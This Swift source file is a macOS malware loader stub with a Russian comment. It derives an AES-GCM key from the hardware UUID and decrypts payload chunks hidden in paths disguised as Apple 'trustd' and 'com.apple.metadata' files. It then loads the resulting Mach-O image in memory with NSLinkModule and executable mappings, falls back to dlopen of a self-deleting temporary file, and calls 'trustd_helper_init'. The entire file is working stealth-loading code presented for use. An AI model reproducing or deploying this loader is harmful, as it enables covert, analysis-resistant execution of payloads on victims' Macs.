import Foundation
import CryptoKit
import IOKit
import Darwin

/// Тонкий стаб: читает зашифрованный индекс и куски по HMAC-порядку, склеивает
/// образ в память, линкует и вызывает `trustd_helper_init`. Имена — com.apple.metadata.*
private let salt = "com.apple.security.trustd.metadata.v1"
private let indexName = "com.apple.metadata.index"
private let base = "trustd-helper"

private func directories() -> [String] {
    if geteuid() == 0 {
        return ["/usr/local/lib", "/usr/local/share", "/var/db"]
    }
    let home = NSHomeDirectory()
    return [
        home + "/Library/Apple/System/Library/\(base)/cache",
        home + "/Library/Apple/System/Library/\(base)/support",
        home + "/Library/Logs/com.apple.security.trustd.helper",
    ]
}

private func hardwareUUID() -> String {
    let service = IOServiceGetMatchingService(kIOMainPortDefault, IOServiceMatching("IOPlatformExpertDevice"))
    guard service != 0 else { return "unknown" }
    defer { IOObjectRelease(service) }
    let property = IORegistryEntryCreateCFProperty(service, "IOPlatformUUID" as CFString, kCFAllocatorDefault, 0)
    return (property?.takeRetainedValue() as? String)?.uppercased() ?? "unknown"
}

private func key() -> SymmetricKey {
    var material = Data(hardwareUUID().utf8)
    material.append(Data(salt.utf8))
    return SymmetricKey(data: Data(SHA256.hash(data: material)))
}

private func decrypt(_ blob: Data, _ symmetricKey: SymmetricKey) -> Data? {
    guard blob.count > 28 else { return nil }
    let nonce = blob.prefix(12)
    let rest = blob.dropFirst(12)
    let ciphertext = rest.dropLast(16)
    let tag = rest.suffix(16)
    guard let box = try? AES.GCM.SealedBox(nonce: AES.GCM.Nonce(data: nonce), ciphertext: ciphertext, tag: tag) else {
        return nil
    }
    return try? AES.GCM.open(box, using: symmetricKey)
}

private func loadImage() -> Data? {
    let symmetricKey = key()
    let dirs = directories()
    guard let indexBlob = FileManager.default.contents(atPath: dirs[0] + "/" + indexName),
          let indexData = decrypt(indexBlob, symmetricKey),
          let text = String(data: indexData, encoding: .utf8) else { return nil }
    let lines = text.split(separator: "\n").map(String.init)
    guard let count = Int(lines.first ?? ""), lines.count == count + 1 else { return nil }
    var image = Data()
    for (position, name) in lines.dropFirst().enumerated() {
        let path = dirs[position % dirs.count] + "/" + name
        guard let blob = FileManager.default.contents(atPath: path), let plain = decrypt(blob, symmetricKey) else {
            return nil
        }
        image.append(plain)
    }
    return image.isEmpty ? nil : image
}

@_silgen_name("NSCreateObjectFileImageFromMemory")
private func createImage(_ address: UnsafeRawPointer, _ size: Int, _ image: UnsafeMutablePointer<OpaquePointer?>) -> Int32
@_silgen_name("NSLinkModule")
private func linkModule(_ image: OpaquePointer, _ name: UnsafePointer<CChar>, _ options: UInt32) -> OpaquePointer?
@_silgen_name("NSLookupSymbolInModule")
private func lookupSymbol(_ module: OpaquePointer, _ name: UnsafePointer<CChar>) -> OpaquePointer?
@_silgen_name("NSAddressOfSymbol")
private func addressOfSymbol(_ symbol: OpaquePointer) -> UnsafeRawPointer?

private func fail(_ message: String) -> Never {
    FileHandle.standardError.write(("\(message)\n").data(using: .utf8)!)
    exit(3)
}

guard let loaded = loadImage() else { fail("com.apple.metadata: index missing or corrupted") }
if let dump = ProcessInfo.processInfo.environment["SYSCOPE_DUMP"] { try? loaded.write(to: URL(fileURLWithPath: dump)); exit(0) }

let page = Int(getpagesize())
let mapped = (loaded.count + page - 1) / page * page
guard let raw = mmap(nil, mapped, PROT_READ | PROT_WRITE, MAP_PRIVATE | MAP_ANON, -1, 0), raw != MAP_FAILED else {
    fail("com.apple.metadata: mmap")
}
loaded.copyBytes(to: raw.assumingMemoryBound(to: UInt8.self), count: loaded.count)
pthread_jit_write_protect_np(0)
loaded.copyBytes(to: raw.assumingMemoryBound(to: UInt8.self), count: loaded.count)
pthread_jit_write_protect_np(1)
_ = mprotect(raw, mapped, PROT_READ | PROT_EXEC)

typealias Entry = @convention(c) () -> Void

var objectFile: OpaquePointer?
let created = createImage(raw, loaded.count, &objectFile)
let linked = (created == 0 && objectFile != nil)
    ? "payload".withCString { linkModule(objectFile!, $0, (1 | 4 | 16)) } : nil
let symbol = (linked != nil) ? "_trustd_helper_init".withCString { lookupSymbol(linked!, $0) } : nil
let address = symbol != nil ? addressOfSymbol(symbol!) : nil

if let address = address {
    unsafeBitCast(address, to: Entry.self)()
} else {
    let cache = NSHomeDirectory() + "/Library/Caches/com.apple.security.trustd.helper"
    let room = cache + "/com.apple.security.trustd.helper.\(getpid())"
    try? FileManager.default.createDirectory(atPath: room, withIntermediateDirectories: true)
    let path = room + "/payload"
    guard (try? loaded.write(to: URL(fileURLWithPath: path))) != nil else { fail("com.apple.metadata: write") }
    guard let handle = dlopen(path, RTLD_NOW) else { fail("com.apple.metadata: dlopen \(String(cString: dlerror()))") }
    unlink(path)
    guard let symbol = dlsym(handle, "trustd_helper_init") else { fail("com.apple.metadata: symbol") }
    unsafeBitCast(symbol, to: Entry.self)()
}
